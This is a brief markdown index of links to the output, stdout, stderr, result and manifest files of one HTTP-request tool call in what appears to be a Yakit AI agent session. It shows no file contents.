- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/29_session_20261201_937c0/task_react-http12700132826youve_discovere-3MpoRLEW/tool_calls/20_do_http_request_base64_precomputed/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/29_session_20261201_937c0/task_react-http12700132826youve_discovere-3MpoRLEW/tool_calls/20_do_http_request_base64_precomputed/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/29_session_20261201_937c0/task_react-http12700132826youve_discovere-3MpoRLEW/tool_calls/20_do_http_request_base64_precomputed/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/29_session_20261201_937c0/task_react-http12700132826youve_discovere-3MpoRLEW/tool_calls/20_do_http_request_base64_precomputed/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/29_session_20261201_937c0/task_react-http12700132826youve_discovere-3MpoRLEW/tool_calls/20_do_http_request_base64_precomputed/manifest.json)
